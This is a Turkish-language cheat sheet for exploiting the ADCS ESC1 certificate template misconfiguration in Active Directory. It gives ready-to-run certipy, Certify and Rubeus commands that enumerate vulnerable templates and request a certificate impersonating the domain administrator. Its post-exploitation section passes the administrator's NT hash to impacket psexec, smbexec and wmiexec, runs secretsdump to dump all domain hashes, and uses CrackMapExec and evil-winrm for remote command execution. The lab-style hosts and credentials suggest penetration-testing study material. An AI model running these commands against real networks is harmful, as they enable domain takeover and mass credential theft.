# ESC1 Koşulları
```text
CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT     -       Sertifika talep eden kullanıcı kendi SAN (Subject Alternative Name) değerini belirleyebilir
Geniş kayıt (enrollment) izni         -       Domain Users, Authenticated Users veya diğer geniş gruplar kayıt olabilir
Yönetici onayı gerekmez               -       Sertifika otomatik olarak verilir
EKU (Extended Key Usage)              -       Client Authentication, Smart Card Logon veya diğer kimlik doğrulama seçenekleri mevcuttur
```

# ESC1 Bayrakları
```text
msPKI-Certificate-Name-Flag      -      0x1 (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)       -       SAN değeri talep eden tarafından belirlenir
msPKI-Enrollment-Flag            -      0x0                                           -       Yönetici onayı yok
```

# ESC1 Keşif (Enumeration)
```bash
certipy-ad find -u 'test@certificate.local' -p 'sako2005!' \
    -dc-ip 192.168.0.150 \
    -ldap-scheme ldap \
    -stdout

Certify.exe find /vulnerable
Certify.exe find /vulnerable /ca:"CA-Server\CA-Name"
```

# LDAP ile ESC1 Keşfi
```bash
ldapsearch -x -H ldap://dc.domain.local \
  -D "user@domain.local" -w 'Password123' \
  -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" \
  "(objectClass=pKICertificateTemplate)" \
  name msPKI-Certificate-Name-Flag msPKI-Enrollment-Flag pKIExtendedKeyUsage
```

# Certipy ile ESC1 Sömürüsü
```bash
# Enumeration
certipy-ad find -u 'test@certificate.local' -p 'sako2005!' -dc-ip 192.168.0.150 -stdout

# Request Administrator TGT
certipy-ad req \
  -u 'test@certificate.local' -p 'sako2005!' \
  -dc-ip 192.168.0.150 \
  -target WIN-CERTIFICATE.certificate.local \
  -ca 'certificate-WIN-CERTIFICATE-CA' \
  -template 'VulnESC1' \
  -upn 'administrator@certificate.local'

# Authenticate
certipy-ad auth -pfx 'administrator.pfx' -dc-ip 192.168.0.150
```

# Certify ve Rubeus ile ESC1 Sömürüsü
```powershell
# Request a certificate on behalf of the Domain Admin
Certify.exe request /ca:"CA-Server\CA-Name" /template:"VulnerableTemplate" /altname:"administrator"

# Convert PEM → PFX (on Linux side)
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Buy TGT with Rubeus
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /password:'' /ptt

# Check whoami
klist
whoami /all
```

# Sömürü Sonrası (Post Exploitation)
```bash
# SMB with NT Hash
impacket-psexec -hashes ':NTHash' administrator@dc.domain.local
impacket-smbexec -hashes ':NTHash' administrator@dc.domain.local
impacket-wmiexec -hashes ':NTHash' administrator@dc.domain.local

# Secretsdump — dump all hashes
impacket-secretsdump -hashes ':NTHash' administrator@dc.domain.local

# CrackMapExec
crackmapexec smb 10.10.10.10 -u administrator -H NTHash --shares
crackmapexec smb 10.10.10.10 -u administrator -H NTHash -x "whoami"

# Evil-WinRM
evil-winrm -i 10.10.10.10 -u administrator -H NTHash
```
